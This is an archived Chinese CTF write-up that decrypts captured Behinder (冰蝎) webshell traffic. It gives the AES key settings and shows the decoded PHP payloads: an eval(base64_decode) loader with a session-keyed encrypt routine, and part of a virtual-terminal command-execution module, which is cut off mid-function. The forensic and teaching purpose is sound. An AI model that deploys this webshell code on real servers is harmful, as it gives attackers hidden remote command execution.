---
title: 冰碧蝎流量题
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/04/12/bing-bi-xie-liu-liang-ti
published_at: '2026-04-12'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 一般这种webshell加密流量的题都喜欢访问文件目录，然后题目也说了是冰鞋的访…
license: 版权归原作者所有
content_hash: sha256:9554e07f4bca92b458de91551a9a1e8302ba3d825ae57aef6b70097d16a58b62
---

> **原文标题**：冰碧蝎流量题
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/04/12/bing-bi-xie-liu-liang-ti>
> **发布日期**：2026-04-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年4月12日2026年4月12日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

一般这种webshell加密流量的题都喜欢访问文件目录，然后题目也说了是冰鞋的访问记录。我首先就是找加密的key等

然后去赛博厨师里面解密密文，给出赛博厨师的配置信息：

```
1. From Base64
2. AES Decrypt
```

AES 参数要这样填：

```
From Base64
AES Decrypt
  Mode: CBC
  Key: 1ca3b8c9c81a5fdc
  Key format: UTF8
  IV: 00000000000000000000000000000000
  IV format: Hex
  Input: Raw
  Output: Raw
```

key是从第一条上传的流量解密出来的，很简单的base64解密即可。直接过滤http

![image-20260412155538268](./images/02.webp)

找到第一条POST方法，得到：

![image-20260412155652249](./images/03.webp)

然后追踪第二条POST流量，此时得知上传已经1774235859.dcic.php文件(即OST /upload/1774235859.dcic.php HTTP/1.1)。

![image-20260412155935838](./images/04.webp)

解密一下发送的密文，解密一下返回的密文：

```bash
assert|eval(base64_decode('QGVycm9yX3JlcG9ydGluZygwKTsNCmZ1bmN0aW9uIG1haW4oJGNvbnRlbnQpDQp7DQoJJHJlc3VsdCA9IGFycmF5KCk7DQoJJHJlc3VsdFsic3RhdHVzIl0gPSBiYXNlNjRfZW5jb2RlKCJzdWNjZXNzIik7DQogICAgJHJlc3VsdFsibXNnIl0gPSBiYXNlNjRfZW5jb2RlKCRjb250ZW50KTsNCiAgICBAc2Vzc2lvbl9zdGFydCgpOyAgLy/liJ3lp4vljJZzZXNzaW9u77yM6YG/5YWNY29ubmVjdOS5i+WQjuebtOaOpWJhY2tncm91bmTvvIzlkI7nu61nZXRyZXN1bHTml6Dms5Xojrflj5Zjb29raWUNCg0KICAgIGVjaG8gZW5jcnlwdChqc29uX2VuY29kZSgkcmVzdWx0KSk7DQp9DQoKZnVuY3Rpb24gRW5jcnlwdCgkZGF0YSkKewogQHNlc3Npb25fc3RhcnQoKTsKICAgICRrZXkgPSAkX1NFU1NJT05bJ2snXTsKCWlmKCFleHRlbnNpb25fbG9hZGVkKCdvcGVuc3NsJykpCiAgICAJewogICAgCQlmb3IoJGk9MDskaTxzdHJsZW4oJGRhdGEpOyRpKyspIHsKICAgIAkJCSAkZGF0YVskaV0gPSAkZGF0YVskaV1eJGtleVskaSsxJjE1XTsKICAgIAkJCX0KCQkJcmV0dXJuICRkYXRhOwogICAgCX0KICAgIGVsc2UKICAgIAl7CiAgICAJCXJldHVybiBvcGVuc3NsX2VuY3J5cHQoJGRhdGEsICJBRVMxMjgiLCAka2V5KTsKICAgIAl9Cn0KJGNvbnRlbnQ9ImEyZEtRVU5PVkhKVk5HMUphMUJuUzBVeWQyWmxNbmRGWmpKUlFWRkpWMjgxUVVGT2VVeGpkbmxJV0UxaU1HdGlhMVZXYzJFNWFHaERiV1ZQTVRKMk5WUjFRbVJKY25KVVpITjBXVWN3ZVV4cWRscDZTa2hSVVVSRFR6bERZbkk1WlZSRk4zcHZSVkpoU0ZoWE5FNXZlRWhUYUZOd1FXeEthVVZLVUZSeGFXNTFZWE5QTkdGc2FqRnBOa1p3UldkVmEzZEVWMlo2UkRnMmVrZFpTbVIxTm1SWU5uRkxTM0l5Y0ROSk9HUTRjbEF3T0dkMU5XOTFNbG94WVRoVFkxQnBPV0kyTUZkT1luTlhjVGs1ZUZkclEwdzJVMjh3VFdWdWIzaFBWMUEyYlhOcE5YWjRSV3RDZUZKVFIzWjZabnA0Ym14VWJFcHJZWE42TWpSMFJrUkZiSFZYZG1oQ1lUTnFOVVJ6WWxaWU1Xc3dOVUoxUkdkQ1ltMUZVRkIyYjJOcmRGZzJVR2hNUTB4TlRWWXdjMDVUV0VsMWEwTnlWR3hWVm5sdWJqUkpVMGc1WVdsUGVsUTRWbkZKUW1GNVRFYzVlazlUUkhsalR6RTJObkJ3U0VoV2RXdG5hRmRLVEdwNmFtbG1aVFpPYTJKdU4wNXBhamxZVlhveVp6aDRVRkp5VHpCc1R6WTBRVzFVWW5kbU1FazBlRmxwZG5OMFRXOVJRMWhuWm1ReFVYQlllSEJzUnpGTldUQkNVemRpY1dwMmExb3liRE51ZG5BeFZXbGFTMjQzZVcxelNVRlhUVTVsYVU1ak1XWmpTMkpaV2pkM1lXZFlkMmRtYjNaS00waERabEpQY1dkUlRqSkRjV3huU200MFdHOVNWVlUzUlZRNVRuSk5URTR6Y1VFeFdGQjBkbkpKWXpjd1FtTk5iRlYzVGtObGFrbGlkRTFUYmtOYVNWaFZhV3gyT1ZacmFtSmhOV0ZvYTNKdFFtMU5lR2MwUjBKNFoyMURjMjltVm1OVmFHZFZlazl0UkUxSVRVNUlTbVk1V0dKSldXMTZWMmQyV2t4cGVWVmtPRmh0TTBzMFFVTlJRbGhxTTBKVVIwdG5NV05SZEdkT1VWQkRhbW8xUXpobVpuUkdkMVJvV2xsM2QzcDBNMEZvVFU1VWQzSkxiblYzVlRsemJVeFVUVlpEZFhORlNubEJSVmhGTkRjMGJuTndiMVJaV1hsb1ZubGtiRmhNYm1OSWQyWTFaSHBQYjA1Q1pEQkdla2hVVUdwaGFHWTNVRVoxWTI5VmVITkRVMFZXTURaV2MyWmhRMHh5ZDNWVmRVbEhhMnRNVGtwTk5rSldOVFkxV0ZBd2MydHlOWE55UlVjMFkwbHJSMm93YmxVMVpIQjRRalpXYzB0dWNHZEZUMVp3TUdsdk5raEJOVWhqVlVOa1UwOXpVRWRtTjI1a2FHUTVlakpyYVhCM1ZXOUZjM1p2YlhkV2ExRjBRV3hpWlRCNFpFeFdNVUp6V21aQmJWTkpXbFZsT1V0TlZVZG9PRmhLUm1oamFsRlVibk5zWW5kQmFVRkZTMWwwU0VWYVoybHJNSFJvY0dSQ1VuWTFWbVZFU0ZGUlYxTlZWbk0xUjNnMGRIYzFTMEk1UmsxeFVGSmpiV0ZoTlVGeU5FbDFjRlJyWVd0eE5EaFBTRlU1Y1VaWlZFVkRlRE5RZEU5aGNVeFdXSHBGVlV0V1JHTkpNV05QVVROV09HWmlVVlZVWWsxb1NIZFlVV3MxUkhscE5HODJaRlpwUjNaRFJWWlJXVTgzWlZoalNEZEVkVmxWTkVGcE4zVnhNVVJOT0hoTFpGSmpkelZ6UlRac2FHdE5UV05VTlRkUWR6aFFhMVExZVZscFMxTlRaR2wxU0hVMFIxWldOSEJWUkZaTE4wZzBZazV0Y0ZnNU5saG9SVkJNZVZoR1RsaGlRMlE1YWxSRU0xTnhhelowT0ZjMk1UVkdTMVZpUmpKVVptYzFUamd3WVhkeU0xUkRTRzlPUmtsRFNXaEZiMnhxV2xnemVGSTRaWFEzVEhWVWFEWmxTR28yTmxkVFRrdDRXbFYzVkVkVVIyaDZhamxHVVZCQ1QweDNZVWd6YWpBNVVYRlRUbkJ5T1hCWU9XSXlkbVIxYldobWMyMDRVV1U1YjBodVNYSjJRVEkwWVhsMFoyUlhSbXMwVGpabldrOHlVMk01U1dWb1UwcGxVMHc0TkVRNVZrNXpVMFYzUmpST05IZ3ljVFpzUkVveWNuWndXRkpsV25sUWVtSlBUMGRqWjFoblkxQm9VV05XVVZocmVVdFViVmRSU2xScVVtOXliMVpXUkc5WGJUUlFTbGhXVGxsMmFIcGtiMU01TVhBeVJIZzNSMUZrWVUxNmJWWmhlbmgzVldGM2RIaExha2hTU2pSc2IxaEVPR1ZHUzNKeU5qaFhTMEZyUVRCT05FTnpkRlJOVFU4eWNIQXpaR3BOUWxCUk0zazJhbGxMU0ZvNFpEaFFOMmhGUTJRNGNVeEhWMEpoVlROUk9HOW5hR1ZoT1ZsM01uQTBkbXRwVW1oWWFHWTNWbTV2YTFCcGVGRjZRekJKV1ZsSVJrRnBORWszZUVwamJrRTFTRUZtWVhVNGJHNWFNRE16T0ZOSE4xaGhWWG8zWWpGclpGcFJZbWh2V2tFd1JWVlhaWFp6VEdKMk5rcHRVbk5vVTBrNGFVNXJhVlozYWtoS2JITnlkV3htTjFoNVVFZGFRV1pWVVhKNlZWaE5lR05oTmt3NVFtcFFPRXhHV0d0QlNGbFpWV05zYzNORmNXVnNkM0ZIVDB0NmFFODJOMjA0VFUweVp6SnFUM2d3VjNoa1oxRklkVmw0WVdkdWNXbDFOR1F5Y0cxcFJESXdWbmx3WTJWb1JHOUdkM1ZFWmtvNVRYTXpSMDFMUm1wWFVqbEVhblkzUkU1RFYxTmFhVE5EWm1GblJEaEVOMkZ2Vm5FNVVXVm1RbU41UXpabGVVODFVSHBJVWxjNFZHZzNVbGRqY1dZeFVFdERObEo2ZEdSNGRHZHllbXByVTFkTVVVdFljVlF6TTNoSGRXaDNiMjFJVTFacFkyUkpZbmMyTW5wVWNreFhlVFZqZFZSRlp6TmhVRlJQZWpKR1ZYWjBiMFZGZG1kc2MzTkVTR2QyVTBJM1NsVnJVa3hSU1ZWR2JHbHNhREZCVlhOSVNrcHRUVXRhWkd4MFNsaDFRa1J1VkhST056WjJla05wT1RkTk9HWXplR3RYVnpJellXYzVOREZJVUZOcVpVdGpXbTEwY1hsdFEzUjFkbFI0ZGtKTFVqUkpRVWxvWjNkQlpVZHhOMUpHYmpGbVRIZGthVFpqTms1T1JEWlJPV0pSY1dac2N6TkxObVpCWTJsbFFUSnVWVUZxWTB4T1RrZGFSV3c9IjskY29udGVudD1iYXNlNjRfZGVjb2RlKCRjb250ZW50KTsNCm1haW4oJGNvbnRlbnQpOw=='));
```

看出base64解密一下(assert|eval(base64_decode(‘QGVycm9yX3JlcG9ydGluZygwKTsNCmZ1bmN0aW9uIG1haW4oJGNvbnRlbnQpDQp7DQoJJHJlc3VsdCA9IGFycmF5KCk7DQoJJHJlc3VsdFsic3RhdHV…….后面的decode这一串)：

```bash
@error_reporting(0);
function main($content)
{
    $result = array();
    $result["status"] = base64_encode("success");
    $result["msg"] = base64_encode($content);
    @session_start();  //初始化session，避免connect之后直接background，后续getresult无法获取cookie

    echo encrypt(json_encode($result));
}

function Encrypt($data)
{
 @session_start();
    $key = $_SESSION['k'];
    if(!extension_loaded('openssl'))
        {
            for($i=0;$i<strlen($data);$i++) {
                 $data[$i] = $data[$i]^$key[$i+1&15];
                }
            return $data;
        }
    else
        {
            return openssl_encrypt($data, "AES128", $key);
        }
}
$content="a2dKQUNOVHJVNG1Ja1BnS0Uyd2ZlMndFZjJRQVFJV281QUFOeUxjdnlIWE1iMGtia1VWc2E5aGhDbWVPMTJ2NVR1QmRJcnJUZHN0WUcweUxqdlp6SkhRUURDTzlDYnI5ZVRFN3pvRVJhSFhXNE5veEhTaFNwQWxKaUVKUFRxaW51YXNPNGFsajFpNkZwRWdVa3dEV2Z6RDg2ekdZSmR1NmRYNnFLS3IycDNJOGQ4clAwOGd1NW91MloxYThTY1BpOWI2MFdOYnNXcTk5eFdrQ0w2U28wTWVub3hPV1A2bXNpNXZ4RWtCeFJTR3Z6Znp4bmxUbEprYXN6MjR0RkRFbHVXdmhCYTNqNURzYlZYMWswNUJ1RGdCYm1FUFB2b2NrdFg2UGhMQ0xNTVYwc05TWEl1a0NyVGxVVnlubjRJU0g5YWlPelQ4VnFJQmF5TEc5ek9TRHljTzE2NnBwSEhWdWtnaFdKTGp6amlmZTZOa2JuN05pajlYVXoyZzh4UFJyTzBsTzY0QW1UYndmMEk0eFlpdnN0TW9RQ1hnZmQxUXBYeHBsRzFNWTBCUzdicWp2a1oybDNudnAxVWlaS243eW1zSUFXTU5laU5jMWZjS2JZWjd3YWdYd2dmb3ZKM0hDZlJPcWdRTjJDcWxnSm40WG9SVVU3RVQ5TnJNTE4zcUExWFB0dnJJYzcwQmNNbFV3TkNlaklidE1TbkNaSVhVaWx2OVZramJhNWFoa3JtQm1NeGc0R0J4Z21Dc29mVmNVaGdVek9tRE1ITU5ISmY5WGJJWW16V2d2WkxpeVVkOFhtM0s0QUNRQlhqM0JUR0tnMWNRdGdOUVBDamo1QzhmZnRGd1RoWll3d3p0M0FoTU5Ud3JLbnV3VTlzbUxUTVZDdXNFSnlBRVhFNDc0bnNwb1RZWXloVnlkbFhMbmNId2Y1ZHpPb05CZDBGekhUUGphaGY3UEZ1Y29VeHNDU0VWMDZWc2ZhQ0xyd3VVdUlHa2tMTkpNNkJWNTY1WFAwc2tyNXNyRUc0Y0lrR2owblU1ZHB4QjZWc0tucGdFT1ZwMGlvNkhBNUhjVUNkU09zUEdmN25kaGQ5ejJraXB3VW9Fc3ZvbXdWa1F0QWxiZTB4ZExWMUJzWmZBbVNJWlVlOUtNVUdoOFhKRmhjalFUbnNsYndBaUFFS1l0SEVaZ2lrMHRocGRCUnY1VmVESFFRV1NVVnM1R3g0dHc1S0I5Rk1xUFJjbWFhNUFyNEl1cFRrYWtxNDhPSFU5cUZZVEVDeDNQdE9hcUxWWHpFVUtWRGNJMWNPUTNWOGZiUVVUYk1oSHdYUWs1RHlpNG82ZFZpR3ZDRVZRWU83ZVhjSDdEdVlVNEFpN3VxMURNOHhLZFJjdzVzRTZsaGtNTWNUNTdQdzhQa1Q1eVlpS1NTZGl1SHU0R1ZWNHBVRFZLN0g0Yk5tcFg5NlhoRVBMeVhGTlhiQ2Q5alREM1NxazZ0OFc2MTVGS1ViRjJUZmc1TjgwYXdyM1RDSG9ORklDSWhFb2xqWlgzeFI4ZXQ3THVUaDZlSGo2NldTTkt4WlV3VEdUR2h6ajlGUVBCT0x3YUgzajA5UXFTTnByOXBYOWIydmR1bWhmc204UWU5b0huSXJ2QTI0YXl0Z2RXRms0TjZnWk8yU2M5SWVoU0plU0w4NEQ5Vk5zU0V3RjRONHgycTZsREoycnZwWFJlWnlQemJPT0djZ1hnY1BoUWNWUVhreUtUbVdRSlRqUm9yb1ZWRG9XbTRQSlhWTll2aHpkb1M5MXAyRHg3R1FkYU16bVZhenh3VWF3dHhLakhSSjRsb1hEOGVGS3JyNjhXS0FrQTBONENzdFRNTU8ycHAzZGpNQlBRM3k2allLSFo4ZDhQN2hFQ2Q4cUxHV0JhVTNROG9naGVhOVl3MnA0dmtpUmhYaGY3Vm5va1BpeFF6QzBJWVlIRkFpNEk3eEpjbkE1SEFmYXU4bG5aMDMzOFNHN1hhVXo3YjFrZFpRYmhvWkEwRVVXZXZzTGJ2NkptUnNoU0k4aU5raVZ3akhKbHNydWxmN1h5UEdaQWZVUXJ6VVhNeGNhNkw5QmpQOExGWGtBSFlZVWNsc3NFcWVsd3FHT0t6aE82N204TU0yZzJqT3gwV3hkZ1FIdVl4YWducWl1NGQycG1pRDIwVnlwY2VoRG9Gd3VEZko5TXMzR01LRmpXUjlEanY3RE5DV1NaaTNDZmFnRDhEN2FvVnE5UWVmQmN5QzZleU81UHpIUlc4VGg3UldjcWYxUEtDNlJ6dGR4dGdyemprU1dMUUtYcVQzM3hHdWh3b21IU1ZpY2RJYnc2MnpUckxXeTVjdVRFZzNhUFRPejJGVXZ0b0VFdmdsc3NESGd2U0I3SlVrUkxRSVVGbGlsaDFBVXNISkptTUtaZGx0Slh1QkRuVHRONzZ2ekNpOTdNOGYzeGtXVzIzYWc5NDFIUFNqZUtjWm10cXltQ3R1dlR4dkJLUjRJQUloZ3dBZUdxN1JGbjFmTHdkaTZjNk5ORDZROWJRcWZsczNLNmZBY2llQTJuVUFqY0xOTkdaRWw=";$content=base64_decode($content);
main($content);
```

再解密没啥了，看看服务端的回显：

```bash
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
```

解密：

```bash
{"status":"c3VjY2Vzcw==","msg":"a2dKQUNOVHJVNG1Ja1BnS0Uyd2ZlMndFZjJRQVFJV281QUFOeUxjdnlIWE1iMGtia1VWc2E5aGhDbWVPMTJ2NVR1QmRJcnJUZHN0WUcweUxqdlp6SkhRUURDTzlDYnI5ZVRFN3pvRVJhSFhXNE5veEhTaFNwQWxKaUVKUFRxaW51YXNPNGFsajFpNkZwRWdVa3dEV2Z6RDg2ekdZSmR1NmRYNnFLS3IycDNJOGQ4clAwOGd1NW91MloxYThTY1BpOWI2MFdOYnNXcTk5eFdrQ0w2U28wTWVub3hPV1A2bXNpNXZ4RWtCeFJTR3Z6Znp4bmxUbEprYXN6MjR0RkRFbHVXdmhCYTNqNURzYlZYMWswNUJ1RGdCYm1FUFB2b2NrdFg2UGhMQ0xNTVYwc05TWEl1a0NyVGxVVnlubjRJU0g5YWlPelQ4VnFJQmF5TEc5ek9TRHljTzE2NnBwSEhWdWtnaFdKTGp6amlmZTZOa2JuN05pajlYVXoyZzh4UFJyTzBsTzY0QW1UYndmMEk0eFlpdnN0TW9RQ1hnZmQxUXBYeHBsRzFNWTBCUzdicWp2a1oybDNudnAxVWlaS243eW1zSUFXTU5laU5jMWZjS2JZWjd3YWdYd2dmb3ZKM0hDZlJPcWdRTjJDcWxnSm40WG9SVVU3RVQ5TnJNTE4zcUExWFB0dnJJYzcwQmNNbFV3TkNlaklidE1TbkNaSVhVaWx2OVZramJhNWFoa3JtQm1NeGc0R0J4Z21Dc29mVmNVaGdVek9tRE1ITU5ISmY5WGJJWW16V2d2WkxpeVVkOFhtM0s0QUNRQlhqM0JUR0tnMWNRdGdOUVBDamo1QzhmZnRGd1RoWll3d3p0M0FoTU5Ud3JLbnV3VTlzbUxUTVZDdXNFSnlBRVhFNDc0bnNwb1RZWXloVnlkbFhMbmNId2Y1ZHpPb05CZDBGekhUUGphaGY3UEZ1Y29VeHNDU0VWMDZWc2ZhQ0xyd3VVdUlHa2tMTkpNNkJWNTY1WFAwc2tyNXNyRUc0Y0lrR2owblU1ZHB4QjZWc0tucGdFT1ZwMGlvNkhBNUhjVUNkU09zUEdmN25kaGQ5ejJraXB3VW9Fc3ZvbXdWa1F0QWxiZTB4ZExWMUJzWmZBbVNJWlVlOUtNVUdoOFhKRmhjalFUbnNsYndBaUFFS1l0SEVaZ2lrMHRocGRCUnY1VmVESFFRV1NVVnM1R3g0dHc1S0I5Rk1xUFJjbWFhNUFyNEl1cFRrYWtxNDhPSFU5cUZZVEVDeDNQdE9hcUxWWHpFVUtWRGNJMWNPUTNWOGZiUVVUYk1oSHdYUWs1RHlpNG82ZFZpR3ZDRVZRWU83ZVhjSDdEdVlVNEFpN3VxMURNOHhLZFJjdzVzRTZsaGtNTWNUNTdQdzhQa1Q1eVlpS1NTZGl1SHU0R1ZWNHBVRFZLN0g0Yk5tcFg5NlhoRVBMeVhGTlhiQ2Q5alREM1NxazZ0OFc2MTVGS1ViRjJUZmc1TjgwYXdyM1RDSG9ORklDSWhFb2xqWlgzeFI4ZXQ3THVUaDZlSGo2NldTTkt4WlV3VEdUR2h6ajlGUVBCT0x3YUgzajA5UXFTTnByOXBYOWIydmR1bWhmc204UWU5b0huSXJ2QTI0YXl0Z2RXRms0TjZnWk8yU2M5SWVoU0plU0w4NEQ5Vk5zU0V3RjRONHgycTZsREoycnZwWFJlWnlQemJPT0djZ1hnY1BoUWNWUVhreUtUbVdRSlRqUm9yb1ZWRG9XbTRQSlhWTll2aHpkb1M5MXAyRHg3R1FkYU16bVZhenh3VWF3dHhLakhSSjRsb1hEOGVGS3JyNjhXS0FrQTBONENzdFRNTU8ycHAzZGpNQlBRM3k2allLSFo4ZDhQN2hFQ2Q4cUxHV0JhVTNROG9naGVhOVl3MnA0dmtpUmhYaGY3Vm5va1BpeFF6QzBJWVlIRkFpNEk3eEpjbkE1SEFmYXU4bG5aMDMzOFNHN1hhVXo3YjFrZFpRYmhvWkEwRVVXZXZzTGJ2NkptUnNoU0k4aU5raVZ3akhKbHNydWxmN1h5UEdaQWZVUXJ6VVhNeGNhNkw5QmpQOExGWGtBSFlZVWNsc3NFcWVsd3FHT0t6aE82N204TU0yZzJqT3gwV3hkZ1FIdVl4YWducWl1NGQycG1pRDIwVnlwY2VoRG9Gd3VEZko5TXMzR01LRmpXUjlEanY3RE5DV1NaaTNDZmFnRDhEN2FvVnE5UWVmQmN5QzZleU81UHpIUlc4VGg3UldjcWYxUEtDNlJ6dGR4dGdyemprU1dMUUtYcVQzM3hHdWh3b21IU1ZpY2RJYnc2MnpUckxXeTVjdVRFZzNhUFRPejJGVXZ0b0VFdmdsc3NESGd2U0I3SlVrUkxRSVVGbGlsaDFBVXNISkptTUtaZGx0Slh1QkRuVHRONzZ2ekNpOTdNOGYzeGtXVzIzYWc5NDFIUFNqZUtjWm10cXltQ3R1dlR4dkJLUjRJQUloZ3dBZUdxN1JGbjFmTHdkaTZjNk5ORDZROWJRcWZsczNLNmZBY2llQTJuVUFqY0xOTkdaRWw="}
```

直接base64解密：

```bash
success
```

然后往下的步骤差不多，追踪，解密：

![image-20260412160909197](./images/05.webp)

```bash
@error_reporting(0);

function main($type, $bashPath = "", $cmd = "",$whatever = "")
{
    $result = array();
    if ($type == "create") {
        create($bashPath);
        $result["status"] = "success";
        $result["msg"] = "ok";
    } else if ($type == "read") {
        @session_start();
        if (isset($_SESSION["readBuffer"]))
        {
        $readContent = $_SESSION["readBuffer"];
        $_SESSION["readBuffer"] = substr($_SESSION["readBuffer"], strlen($readContent));
        session_write_close();
        $result["status"] = "success";
        $result["msg"] = $readContent;
        }
        else
        {
         $result["status"] = "fail";
        $result["msg"] = "Virtual Terminal fail to start or timeout";
        }

    } else if ($type == "write") {
        $cmd = base64_decode($cmd);
        @session_start();
        $_SESSION["writeBuffer"] = $cmd;
        session_write_close();
        $result["status"] = "success";
        $result["msg"] = "ok";
    }
    else if ($type == "stop") {
        @session_start();
         $_SESSION["run"] = false;
        session_write_close();
        $result["msg"] = "stopped";
        $result["status"] = "success";
    }
    $result["status"] = base64_encode($result["status"]);
    $result["msg"] = base64_encode($result["msg"]);
    echo encrypt(json_encode($result));
}

function getSafeStr($str){
    $s1 = iconv('utf-8','gbk//IGNORE',$str);
    $s0 = iconv('gbk','utf-8//IGNORE',$s1);
    if($s0 == $str){
        return $s0;
    }else{
        return iconv('gbk','utf-8//IGNORE',$str);
    }
}

function create($bashPath)
{
    set_time_limit(0);
    @session_start();
   $_SESSION["readBuffer"] = "";
    session_write_close();
    $win = (FALSE !== strpos(strtolower(PHP_OS), 'win'));
    if ($win) {
        $outputfile = sys_get_temp_dir() . DIRECTORY_SEPARATOR . rand() . ".txt";
        $errorfile = sys_get_temp_dir() . DIRECTORY_SEPARATOR . rand() . ".txt";
    }
    $descriptorspec = array(
        0 => array(
            "pipe",
            "r"
        ),
        1 => array(
            "pipe",
            "w"
        ),
        2 => array(
            "pipe",
            "w"
        )
    );
    if ($win) {
        $descriptorspec[1] = array(
